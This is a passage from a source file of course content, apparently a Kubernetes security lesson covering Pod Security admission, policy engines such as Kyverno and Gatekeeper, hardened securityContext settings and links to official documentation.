      answer: 'Not with `edit`. A Namespace is a cluster-scoped object, and the built-in `edit` and `admin` roles don’t allow changing it. That’s deliberate: whoever can edit a namespace’s labels can switch off its Pod Security. Guard `patch` and `update` on namespaces as carefully as cluster-admin. For debugging, the route that fits restricted is `kubectl debug --profile=restricted`, which adds an ephemeral container to a running Pod. It needs its own permission, which `edit` doesn’t include either, as you’ll see in [Debugging and Observability](lesson:debugging-and-observability).',
    },
    { kind: 'heading', text: 'Rules of your own: policy engines' },
    {
      kind: 'text',
      text: 'Pod Security admission has exactly three cards, and you can’t write a fourth. Acme soon wants rules it doesn’t cover: images must come from `registry.example.com`, no image may use the `latest` tag, every Pod needs a `team` label, every container must set a memory limit.\n\nFor these, teams add a **policy engine**: another admission controller, usually running as a webhook, that checks objects against rules you write as Kubernetes objects. Kubernetes also has a built-in option for simple checks.',
    },
    {
      kind: 'table',
      columns: ['Tool', 'Rules written in', 'Good to know'],
      rows: [
        ['Pod Security admission', 'Nothing to write: three fixed levels', 'Built in. Covers only Pod security fields.'],
        ['ValidatingAdmissionPolicy', 'CEL, a small expression language', 'Built in and stable since Kubernetes 1.30. Validation only, no extra components to run.'],
        ['Kyverno', 'YAML that looks like the objects it checks', 'A CNCF project. Can also change objects (mutate) and create new ones.'],
        ['OPA Gatekeeper', 'Rego, the policy language of Open Policy Agent', 'A template holds the logic; separate constraints apply it with parameters.'],
      ],
    },
    {
      kind: 'text',
      text: 'Many clusters use Pod Security admission for the standard safety rules, because it’s built in and has nothing to misconfigure. They add one policy engine for the organization’s own rules. A webhook adds a little latency to every matching request, and when it’s down, its failure policy decides whether those requests are rejected or let through.\n\n**Use the built-in guard for the standard rules, and a policy engine only for the rules that are yours.**',
    },
  ],
  takeaways: [
    'With no `securityContext`, a container runs as the image’s user (often root), keeps the runtime’s default capabilities, may escalate privileges, has a writable filesystem, no seccomp filter and a mounted API token.',
    'The hardened form: `runAsNonRoot` plus a numeric `runAsUser`, `seccompProfile: RuntimeDefault`, `allowPrivilegeEscalation: false`, `capabilities: drop: ["ALL"]`, `readOnlyRootFilesystem` with an `emptyDir` for scratch, and no token if the app never calls the API.',
    'The Pod Security Standards have three levels: **privileged** (no rules), **baseline** (no reaching for the node) and **restricted** (give up the default powers too).',
    'Pod Security admission applies them per namespace with labels. **Enforce** rejects Pods only; **warn** and **audit** also check Deployments and other workloads.',
    'Roll out with warn and audit first, dry-run the enforce label, then enforce. Running Pods are never evicted, but the next rollout must comply.',
    'For rules beyond the three levels, use ValidatingAdmissionPolicy, Kyverno or Gatekeeper.',
  ],
  explainIt:
    'By default a Pod gets whatever the image and runtime give it: often root, default capabilities, privilege escalation, a writable filesystem, no seccomp filter and a mounted token. So every Pod gets a securityContext: runAsNonRoot with a numeric runAsUser, RuntimeDefault seccomp, no privilege escalation, all capabilities dropped and a read-only root filesystem. To make that a rule, I label each namespace with a Pod Security Standard, usually restricted for apps. When I tighten a namespace, I start with warn and audit, fix what they report, dry-run the enforce label, then turn it on. Enforce checks Pods, not Deployments, so a bad Deployment shows up as FailedCreate events on its ReplicaSet. For our own rules, such as allowed registries, I add ValidatingAdmissionPolicy or a policy engine like Kyverno.',
  references: [
    {
      title: 'Pod Security Standards',
      url: 'https://kubernetes.io/docs/concepts/security/pod-security-standards/',
      source: 'Kubernetes documentation',
      note: 'Every field the baseline and restricted levels check, with allowed values. Reference material.',
    },
    {
      title: 'Pod Security Admission',
      url: 'https://kubernetes.io/docs/concepts/security/pod-security-admission/',
      source: 'Kubernetes documentation',
      note: 'Modes, version labels, workload objects and exemptions, in detail.',
    },
    {
      title: 'Apply Pod Security Standards at the Namespace Level',
      url: 'https://kubernetes.io/docs/tutorials/security/ns-level-pss/',
      source: 'Kubernetes documentation',
      note: 'A short hands-on tutorial with a local cluster that shows the exact warning output. Beginner friendly.',
    },
    {
      title: 'Enforce Pod Security Standards with Namespace Labels',
      url: 'https://kubernetes.io/docs/tasks/configure-pod-container/enforce-standards-namespace-labels/',
      source: 'Kubernetes documentation',
      note: 'How to dry-run and roll out enforce labels on existing namespaces.',
    },
  ],
});
